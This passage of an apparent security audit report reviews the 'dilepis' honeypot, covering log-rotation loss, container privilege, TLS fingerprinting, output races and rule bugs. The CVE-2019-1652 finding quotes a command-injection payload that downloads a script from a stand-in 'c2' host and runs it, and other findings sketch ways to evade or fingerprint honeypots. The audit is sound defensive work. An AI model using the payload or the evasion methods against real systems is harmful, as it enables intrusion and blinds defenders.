The documented crontab is `cp .../dilepis.json .../dilepis.json-$(date +\%s) && > .../dilepis.json`. This is a classic check-then-act race: the python process holds the file open in O_APPEND (entrypoint's `>>`) and keeps appending during and after the cp; anything appended after cp reads its final block but before `>` truncates is in neither the copy nor the (now-empty) live file. The job also never prunes `dilepis.json-<ts>` archives and the live file has no size cap.

### Exploit scenario

Rotation fires at exactly 00:00, 02:00, etc. (schedule publicly documented in the repo). Attacker launches the real exploit at HH:00:00; the EXPLOITATION record is appended after cp's final read but before truncation and is destroyed, so the intrusion never reaches downstream tooling.

### Preconditions

- Request lands in the sub-second cp/truncate window (schedule is publicly documented and predictable; organic loss under continuous scanning traffic is statistically certain over the deployment lifetime)

### How to fix

The property is atomic, lossless rotation. Replace the cp+truncate crontab line in readme.md with rename-based rotation (`mv` + writer reopen/restart, exploiting the O_APPEND writer's inode handle) or logrotate with non-copytruncate semantics; add pruning/compression of old archives.

### Adversarial verification

**Verdict:** TRUE_POSITIVE (confidence: 8/10) — Classic copytruncate loss window verified end-to-end in code (entrypoint.sh:7 O_APPEND + per-record flush at dilepis.py:44-45, host bind mount at docker-compose.yml:11, documented cp-then-truncate at readme.md:20); records landing between cp's final read and the truncate are destroyed from both archive and live file, deterministically, on a publicly documented schedule — the ms-scale window tempers only the targeted-evasion scenario, not the guaranteed loss mechanism.

Verifier reasoning (verbatim):

> **The write path (verified in code)** — entrypoint.sh:7: `python3 dilepis.py >> /dilepis/logs/dilepis.json`. Bash opens the file O_WRONLY|O_CREAT|O_APPEND; python inherits it as fd 1. dilepis.py:44-45 (`publisher`): each detection record is `print(json.dumps(data))` followed by `sys.stdout.flush()` — so every record is written to the file in real time. With O_APPEND each write() lands atomically at the current EOF. docker-compose.yml:11: the host-side cron job operates on the *same inode* the container process holds open.
>
> **POSIX semantics of the race** — cp reads sequentially until read() returns 0. Any record appended **after cp's final data read but before the shell's open(..., O_TRUNC)** exists only in the live file, whose length is then reset to 0. That record ends up in **neither** the archive **nor** the live file — it is destroyed, not merely delayed. This is the exact loss window logrotate's own documentation warns about for copytruncate. Because the writer fd is O_APPEND, post-truncate writes correctly restart at offset 0 (no sparse-hole corruption) — but that does nothing to recover the destroyed bytes. Window size: milliseconds on an idle box; longer under load. And it recurs deterministically 12 times/day, forever, with no &&-ordering trick able to close it.
>
> **Counterarguments considered** — "The window is negligible (ms) and sub-second timing is unknowable": strongest objection; a single-shot evasion attempt has low per-attempt probability. But (a) the schedule is published in the repo to the second, so the attacker only needs to spray near HH:00:00 across successive rotations; (b) independent of any attacker, this is an internet-exposed honeypot receiving continuous background scanning — over months at 12 rotations/day, organic destruction of detection records is a statistical certainty. "O_APPEND makes writes atomic, so the window is empty": no — atomicity protects against interleaved appends, not against O_TRUNC from another process. "Records are buffered, nothing is written in the window": no — flush after every record guarantees real-time writes. "It's just a readme, not shipped code": the crontab line is the repository's documented, mandatory deployment step 3, and docker-compose.yml's bind mount exists specifically to enable it.

---

## [MEDIUM] Root container with pivot tooling and writable host threat-intel mount

`docker-compose.yml:10` · missing-container-hardening / excessive privilege · confidence 0.7

### Impact

If the deliberately-attacked honeypot process is ever compromised, the attacker is immediately root inside a container that ships rsync and an SSH client and has read-write access to the host's threat-intelligence log directory. They can poison, forge, or wipe the entire intel feed consumed downstream and use the tooling to pivot. For a system whose sole job is absorbing hostile traffic, there is no containment layer at all.

### Description

docker-compose.yml runs the service with default privileges: no `cap_drop`, no `security_opt: [no-new-privileges:true]`, no `read_only: true`, no `user:`, no memory/pids limits, and a RW bind mount `/home/ubuntu/honeypot/logs:/dilepis/logs`. The Dockerfile (line 5) installs rsync and openssh-client in the runtime image (dead weight for dilepis.py) and never adds a USER directive, so python runs as uid 0.

### Exploit scenario

An attacker who finds a code-execution bug in the Python 3 stdlib HTTP stack or a future rule module gets a root shell in the container, truncates `/dilepis/logs/dilepis.json` and writes forged JSON records to feed false intel downstream (or deletes evidence of their own activity), then uses the bundled ssh/rsync clients to probe the internal network.

### Preconditions

- Attacker first achieves code execution or an arbitrary-file-write primitive inside the container (no such bug currently identified in the Python code)

### How to fix

The property is least privilege for an internet-facing sacrificial workload. In the Dockerfile, drop rsync/openssh-client and add a non-root USER that owns /dilepis; in docker-compose.yml add `cap_drop: [ALL]`, `security_opt: [no-new-privileges:true]`, `read_only: true` with tmpfs scratch, `mem_limit` and `pids_limit`.

### Adversarial verification

**Verdict:** TRUE_POSITIVE (confidence: 8/10) — Every factual claim verified (root, no hardening options, unused pivot tooling, RW host mount to the critical threat-intel archive); the unmet-RCE precondition is honestly disclosed and already priced into the MEDIUM rating, and the system's own threat model rates this exact config as evidence for an unmitigated critical-impact threat, taking it out of the "low-impact best-practice" exclusion.

Verifier reasoning (verbatim):

> **Factual accuracy — verified line by line.** docker-compose.yml (lines 10-11): No cap_drop, no security_opt, no read_only, no user:, no mem_limit/pids_limit. The volume has no :ro suffix, so it is a RW host bind mount (and must be RW, since entrypoint.sh appends to /dilepis/logs/dilepis.json — the mount itself is intended design; its combination with root + zero containment is the finding). Dockerfile (line 5): `apt-get install -y python3-pip rsync openssh-client`, and no USER directive anywhere, so the process runs as uid 0. I grepped the entire image tree: rsync/ssh are referenced by nothing — not the entrypoint, not any Python file, no subprocess/os.system anywhere. They are confirmed dead weight that exists solely as post-exploitation capability. Request path: pure Python stdlib — no eval/exec/pickle/yaml on attacker data, no file writes from attacker input, no shell-out. The finding's concession is correct: no code-execution or file-write primitive currently exists in the request path.
>
> **The defense-in-depth question, weighed honestly.** Case for FALSE_POSITIVE (exclusion rule 12): the exploit scenario requires an RCE that doesn't exist — on a strict reading, a best-practice violation without a concrete exploit path. Case for TRUE_POSITIVE: exclusion 12 is scoped to **low-impact** best-practice violations. This is not low-impact, and the "sacrificial workload" argument fails on the system's own terms: the threat model rates host/container integrity as a critical asset and carries dedicated threat T1 — container compromise and host pivot — impact critical, status unmitigated, citing this exact config as evidence. The RW host mount means container compromise alone — no escape needed — grants root write access to the threat-intel archive on the host, i.e., the ability to forge or destroy the product of the entire system. The workload's exposure profile is the worst case for this class of gap: it parses 100% hostile traffic on three internet-facing ports, 24/7, with restart: always, indefinitely, on an unpinned base image. Severity is already calibrated for the unmet precondition: MEDIUM, matching the threat model's critical-impact × rare-likelihood and the independent prior analysis (CWE-250, Medium).
>
> **Reasons the finding could be wrong — hunted, none survived.** Is the mount actually RW? Yes. Are rsync/openssh actually used (e.g., log shipping)? No — zero references anywhere in the image. Does anything already constrain the container (seccomp default aside)? No — compose file is bare. Is MEDIUM inflated? No — a defense-in-depth gap with critical consequence, near-certain hostile contact, rare trigger likelihood, and a trivial fix is textbook MEDIUM.

---
## [MEDIUM] Static D-Link persona TLS certificate correlates all honeypot deployments

`dilepis-image/dilepis/dilepis.py:13` · cross-deployment cryptographic identity reuse / honeypot fingerprinting · confidence 0.65

### Impact

Internet-wide scanners (Censys, Shodan) index TLS certificate fingerprints; one query for the cert hash enumerates every dilepis instance worldwide. Attackers can build and share a blocklist of all deployments, permanently destroying honeypot covertness across the whole fleet. A single leaked or scanned instance burns every other instance.

### Description

CERT_PATH/KEY_PEM_PATH are hardcoded to `ssl/dlink_certificate.pem` / `ssl/dlink_key.pem`. Nothing in the Dockerfile, entrypoint.sh, or Python code generates a per-deployment key or certificate — the operator drops one static pem pair into `dilepis-image/dilepis/ssl/` and `COPY . .` bakes it into the image, so every deployment built from that image serves the byte-identical certificate (same fingerprint, serial, public key). If the pem is an authentic D-Link certificate extracted from firmware, its private key is public knowledge, which is itself a honeypot tell.

### Exploit scenario

An attacker connects once to any dilepis instance on 443, records the served certificate's SHA-256 fingerprint, then searches Censys for that fingerprint. The result set is the complete list of dilepis honeypots; the attacker's botnet skips those IPs.

### Preconditions

- Deployments share the same pem pair (strongly implied by the static path and absence of any key-generation logic; the pem itself is gitignored so not directly verifiable)

### How to fix

The property is that the served TLS identity does not uniquely and globally identify the honeypot fleet. Generate the key pair and certificate at container start (in entrypoint.sh, before launching dilepis.py) per deployment, templating the persona's subject/issuer fields and validity window with realistic per-instance variation, rather than shipping one static `ssl/dlink_key.pem`.

### Adversarial verification

**Verdict:** TRUE_POSITIVE (confidence: 7/10) — static baked TLS cert on exposed port 443 with no per-deployment generation/rotation anywhere in image or docs is fully verified and makes cert-fingerprint correlation of deployments trivially feasible; confidence capped below 8 because the fleet-wide byte-identical reuse and the pem's provenance rest on inference, as the gitignored pem's content and operators' actual build practice are outside the repo.

Verifier reasoning (verbatim):

> **The flagged code (verified).** dilepis.py lines 13-15 hardcode the cert/key paths, consumed at line 112 by ssl.wrap_socket. The HTTPS listener is real and externally reachable: basic_https.py declares port 443, and docker-compose.yml maps 443:443 on an internet-exposed honeypot host. Any unauthenticated TLS handshake retrieves the certificate.
>
> **No generation logic anywhere (verified).** Dockerfile: no openssl invocation. entrypoint.sh: just loops python3 dilepis.py. No Python code creates keys/certs; grep for openssl|generate|x509|self-sign across all files returns nothing outside analysis artifacts. No .dockerignore exists, so COPY . . bakes whatever pem the operator dropped into the image. readme.md build instructions say nothing about supplying or rotating a certificate — there is no documented or coded per-deployment cert workflow at all.
>
> **Git history (verified).** The pem pair was never committed: the repo added only dilepis-image/.gitignore (*.pem) and ssl/.gitkeep. So the certificate's actual content (whether it's an authentic D-Link firmware cert with a publicly known private key) is unverifiable from this repo — that sub-claim is speculation.
>
> **Stress-testing.** Weakness: the "byte-identical across the whole fleet" claim is inference — an operator could in principle drop a different pem into each build. But the repo offers no mechanism, config knob, or documentation for that; the single static path, single build context, and single baked image make one shared pem the only supported workflow. Even for a fleet of one, the cert is static and never rotates, so once its fingerprint is known the host is permanently identifiable. Minor scanner error: the claim the cert "never matches" the emulated personas overstates — the rule set does include D-Link CVEs, so a D-Link cert is not persona-inconsistent. Certificate-fingerprint pivoting via Censys/Shodan is a standard, low-effort, well-documented honeypot-hunting technique (the same class of issue that unmasked default Kippo/Cowrie certs).

---

## [MEDIUM] Concurrent publisher prints from port threads can interleave JSON lines

`dilepis-image/dilepis/dilepis.py:44` · concurrency / log-feed-corruption · confidence 0.6

### Impact

Detection records from the port-80, 443, and 37215 server threads are written to the same stdout with non-atomic print calls, so two simultaneous detections can merge onto one line or split across lines. Downstream JSON-lines parsers then drop or misparse both records, losing captured exploit data. An attacker can deliberately induce this by hitting two ports at once.

### Description

`publisher()` runs in each per-port server thread and does `print(json.dumps(data))` then `sys.stdout.flush()`. CPython's print performs two separate writes (the text, then the newline) with no lock spanning them, and the shared stdout (block-buffered when redirected to dilepis.json by entrypoint.sh) offers no line atomicity guarantee across threads for records that exceed the 8 KB text-buffer chunk size — and record size is attacker-controlled (path, headers, body are all embedded verbatim). There is no lock, queue, or single writer thread serializing publications.

### Exploit scenario

Attacker floods port 80 with oversized CVE-2023-1389 GETs while simultaneously flooding port 37215 with CVE-2017-17215 POSTs. Under sustained concurrency, interleavings produce lines that are not valid JSON; the SIEM ingesting dilepis.json discards them, and the exploit commands captured in those records are lost.

### Preconditions

- Concurrent requests on at least two different honeypot ports (trivially attacker-controllable)
- Records large enough (>8 KB, attacker-controllable via path/headers/body) or timing luck to force a buffer flush between print's two writes

### How to fix

The property is that each published record is exactly one atomic, valid JSON line. In `Dilepis.publisher`, serialize output: guard the write with a module-level `threading.Lock` and emit via a single `sys.stdout.write(json.dumps(data) + '\n')` call before flushing.

### Adversarial verification

**Verdict:** TRUE_POSITIVE (confidence: 8/10) — Unsynchronized `print` from multiple port-server threads to shared block-buffered stdout can tear JSON lines; attacker controls both the required cross-port concurrency and the record size (>8 KB via path/headers/body) that forces a GIL release between print's payload and newline writes, corrupting the detection feed that is the honeypot's product. The scanner's mechanism is only imprecise about small records; the exploit path stands.

Verifier reasoning (verbatim):

> The Dockerfile sets no PYTHONUNBUFFERED and entrypoint.sh runs plain `python3 dilepis.py >> /dilepis/logs/dilepis.json`, so stdout is TextIOWrapper(write_through=False) over an 8 KB BufferedWriter over FileIO — the block-buffered analysis applies.
>
> **Code behavior (dilepis.py:44).** `publisher()` does `print(json.dumps(data))` then `sys.stdout.flush()`. CPython's builtin_print performs two separate `file.write()` calls — the text, then `'\n'` — with no lock spanning them. There is no lock, queue, or single-writer thread anywhere in the image.
>
> **Concurrency is real and attacker-controllable.** `main()` spawns one thread per port, each running its own single-threaded HTTPServer. Rules bind ports 80, 443, and 37215, and docker-compose.yml exposes all three to the internet. Within one port requests are serialized, but requests on two different ports execute `publisher()` concurrently on the shared stdout. `engine.scan()` falls back to the unknown rule, so *every* request on *every* port produces a publish.
>
> **Precise CPython I/O semantics (the crux).** Each individual TextIOWrapper.write() is atomic (encoded bytes are appended to the pending-bytes list under the GIL), so interleaving happens at write-call granularity — i.e., exactly between print's payload write and its newline write. While inside builtin_print (C code), preemptive GIL switches are not honored; a switch there requires the *first* write to actually release the GIL. That happens when the encoded record exceeds TextIOWrapper's chunk_size (8192), forcing writeflush → BufferedWriter.write, and the data overflows/bypasses the 8 KB buffer, triggering raw os.write wrapped in Py_BEGIN_ALLOW_THREADS. During that release, the other port's thread runs its entire publisher(); on-disk result: A_payload + B_record\n + \n — one merged non-JSON line plus an empty line; both records are lost to a JSON-lines consumer. So the scanner's claim that *any* flood tears lines is slightly overstated — for small records the flush-after-every-print pattern keeps the pending buffer near-empty. But that protection is size-dependent, and:
>
> **Record size is attacker-controlled and unbounded.** `Request.get_dict()` embeds the full request line/path (http.server accepts up to 65536 bytes), *all* headers verbatim via headers.as_string(), and the entire POST body per Content-Length. One crafted request trivially yields a JSON record far above 8 KB, deterministically forcing the mid-print GIL-release path on every such request. Under concurrent floods, torn lines occur at a practical rate, and are retryable.
>
> **Protections hunted for, none found:** no lock/queue/single-writer; no line-length cap on logged fields; no per-record O_APPEND single-write (a single os.write of a whole line would be atomic — this code does the opposite); no post-processing/validation of the feed; not dead code (it is the core logging path).

---

## [LOW] Sets report.text instead of response_text; 201 reply carries index.html body

`dilepis-image/dilepis/detection/rules/CVE_2022_22947.py:41` · intel-corruption / fingerprinting (wrong report field) · confidence 0.85

### Impact

Attackers verifying exploit success see an implausible 201-with-router-homepage response and can flag the host as fake. Log consumers see an undocumented `text` field instead of the intended response indication.

### Description

On a successful CVE-2022-22947 exploit match the rule sets `report.response_code = 201` but `report.text = 'Created'` — `text` is not one of the fields `process_request` consumes for the response body (`response_text` is). The honeypot therefore replies 201 Created with the generic index.html HTML body, unlike a real Spring Cloud Gateway (which returns an empty 201) — a behavioral tell — and the stray `text` field pollutes the published record schema.

### Exploit scenario

Attacker sends a well-formed CVE-2022-22947 route-creation POST; response is 201 with an HTML index-page body, which no genuine Spring gateway produces, revealing the deception.

### Preconditions

- Attacker sends a fully well-formed exploit and inspects the response body

### How to fix

The property is that the mimicked response must match the real service. In `Cve_2022_22947.parse_request` (line 41), set `report.response_text = b''` (empty 201 body, matching Spring) instead of `report.text = 'Created'`.

### Adversarial verification

**Verdict:** TRUE_POSITIVE (confidence: 8/10) — `report.text` is provably never consumed by `process_request` (only `response_text`/`response_code`/`response_headers` are), so a well-formed unauthenticated exploit POST gets 201 with the generic HTML index body instead of the empty body a real Spring Cloud Gateway returns, and the stray `text: 'Created'` key leaks into the published JSON record; severity is correctly LOW.

Verifier reasoning (verbatim):

> **What consumes the report (dilepis.py:53-72)** — `process_request` reads exactly three fields from the detection dict: `response_text` (body), `response_code`, `response_headers`. It never reads `text`. I grepped the whole codebase — `report.text` / `detection['text']` is consumed nowhere. So the scanner's core claim is correct: `resp.code` becomes 201 (consumed); `resp.text` stays the default — the contents of index.html, served with Content-type: text/html; the 'Created' string is dead for response purposes.
>
> **Record pollution confirmed** — `Report.get_dict()` returns `dict(self.__dict__)`, so the instance assignment `text = 'Created'` lands in the published JSON. `publisher()` strips only `response_text`, so the stray `text` key is emitted only for this one rule — a schema inconsistency across rules (all other rules correctly use `response_text`, e.g. this same rule's GET branch at line 47).
>
> **The behavioral tell** — A real Spring Cloud Gateway actuator responds to route-creation POST with 201 Created and an **empty body**. This honeypot responds 201 Created with an HTML body. The honeypot clearly *intends* to mimic the Spring exploit flow — the GET branch fakes `{"filters": ["'Permission denied"]}` as command output — so the POST body leaking HTML mid-exploit-chain breaks the mimicry. Intent is unambiguous: the author likely meant `response_text = b''` or confused the field. This is a bug, not intended design.
>
> **Scanner inaccuracies (minor, non-fatal)** — index.html is a near-empty HTML skeleton, not a "D-Link-style index page" as the description says. This slightly weakens the fingerprint's distinctiveness but doesn't change the fact: no real Spring gateway returns an HTML body on this 201.

---

## [LOW] unquote before field-splitting truncates captured commands containing %26

`dilepis-image/dilepis/detection/rules/CVE_2019_1652.py:42` · intel-corruption / decode-order-bug · confidence 0.7

### Impact

For CVE-2019-1652 exploit captures, any command payload containing a URL-encoded ampersand (%26, e.g. shell `&&` chaining or URLs with query strings inside wget commands) is truncated at the first decoded `&` — and because the inner command regex then fails to match, the command is recorded as empty. The logged command is a falsified version of what the attacker actually ran — degrading the exploit-intel this rule exists to collect.

### Description

The rule applies `unquote(request.post_body)` to the whole body first, then splits fields with `common_name=(.*?)(?:&|$)`. After decoding, %26 sequences inside the common_name value become literal `&` characters and terminate the non-greedy capture early. The correct order (used by CVE_2023_1389.py) is to isolate the field on the raw body first, then unquote only the captured value.

### Exploit scenario

A botnet posts `common_name=a'$(cd /tmp%26%26wget http://c2/x.sh%26%26sh x.sh)'` to /certificate_handle2.htm?type=4. After the premature unquote, the capture stops at the first `&`; the truncated capture lacks the closing `)'` required by the inner regex, so `report.command` stays None and is logged as an empty string — the C2 URL and dropper stages, the most valuable intel, are missing from the record.

### Preconditions

- Exploit payload contains percent-encoded `&` inside the common_name value (mandatory encoding for multi-stage `&&` droppers in form-urlencoded bodies)

### How to fix

The property is that field extraction operates on the encoded form and decoding happens per-value. In `Cve_2019_1652.parse_request`, run the common_name findall against the raw `request.post_body`, then apply `unquote` to the captured value before the inner `$()` command regex — mirroring the order already used in CVE_2023_1389.py.

### Adversarial verification

**Verdict:** TRUE_POSITIVE (confidence: 9/10) — unquote-before-split verifiably destroys command capture for any CVE-2019-1652 payload containing %26 (mandatory encoding for multi-stage `&&` droppers); the code path is live on port 80 with no upstream protection, and the structured command field is recorded as empty exactly when the intel is most valuable. Only the raw-body fallback in the log keeps severity at LOW.

Verifier reasoning (verbatim):

> **Code walkthrough (line 42)** — Character-by-character with the exploit payload `common_name=a'$(cd /tmp%26%26wget http://c2/x.sh%26%26sh x.sh)'&country=A`: (1) unquote decodes %26 → &; (2) `common_name=(.*?)(?:&|$)` is non-greedy, so it stops at the **first** `&` — which is now one of the decoded `&&` inside the command; captured field: `a'$(cd /tmp`; (3) the inner regex `\'\$\((.*?)\)\'` requires both `'$(` and a closing `)'` — the truncated capture has no `)'`, so cmd_matches is empty and report.command stays None; (4) `Report.get_dict()` converts command=None to '' for EXPLOITATION verdicts — so the structured command field is recorded as **empty**, not merely truncated. Whenever the %26 is inside `$(...)`, the closing `)'` always falls after the truncation point, so the command is lost entirely.
>
> **Reachability** — the rule declares port=80, so it runs on every request the honeypot receives on port 80; not dead code. request.py reads the POST body raw and decodes only latin-1 — no upstream URL-decoding — so the percent-encoding reaches line 42 intact.
>
> **Precondition realism** — In application/x-www-form-urlencoded bodies, a literal `&` inside a value would split the field on the real Cisco RV320 target, so working exploits **must** encode `&` as %26. Multi-stage droppers (`cd /tmp && wget ... && sh ...`) are the norm for this CVE's botnet activity (it was mass-exploited ITW). So the precondition is common, not exotic.
>
> **Counterarguments considered** — Is intel actually lost? The full raw post_body is included in the report, so an analyst could manually recover the command — a genuine mitigating factor, hence LOW severity — but the structured command field, the product of this system, is systematically empty for exactly the most valuable payload class. Intended design? No: sibling rules show the correct pattern (CVE_2023_1389.py isolates the field first, then unquotes only the captured value), and recent commit history shows command-capture fidelity is actively maintained as the product.

---

## Dropped Findings

- **[FP]** `dilepis-image/dilepis/detection/rules/CVE_2019_1652.py:35` honeypot fingerprinting / protocol mimicry flaw (crypto) — The "credentials never logged" claim is wrong (raw post_body with credentials is published in every JSON record), and the cookie-format tell adds no fingerprinting capability beyond the verifiable, strictly larger tells (default Server: BaseHTTP banner and empty index page) while the real-RV320 cookie-structure claim is unverifiable speculation. (FALSE_POSITIVE, 7/10)
- **[FP]** `dilepis-image/dilepis/dilepis.py:112` detection availability / fragile TLS startup (crypto) — Mechanism is real but the only trigger is an operator build-time omission that fails loudly on first startup; no attacker-reachable path, Python 3.12 concern is speculative drift, and the exclusion rules bar operational findings without a concrete trigger against a functioning sensor. (FALSE_POSITIVE, 8/10)
- **[FP]** `dilepis-image/Dockerfile:1` supply-chain / unpinned dependencies (generic-infra) — Factually accurate observations, but the exploit path is generic registry/mirror-compromise speculation (and the apt-mirror leg fails against APT's signature verification); supply-chain best-practice/hygiene item barred by exclusion rules 10 and 12. (FALSE_POSITIVE, 8/10)
- **[DUP of #1]** `dilepis-image/dilepis/request.py:19` honeypot-blinding / unbounded-allocation (python) — same root cause as the Content-Length finding (one fix in Request.__init__ resolves both); merged into the canonical finding's description.

Consolidation note: 39 raw finding blocks from the 4 researchers were consolidated to 17 distinct findings before verification; the 22 merged blocks were same-defect reports by multiple researchers (corroboration recorded per finding).
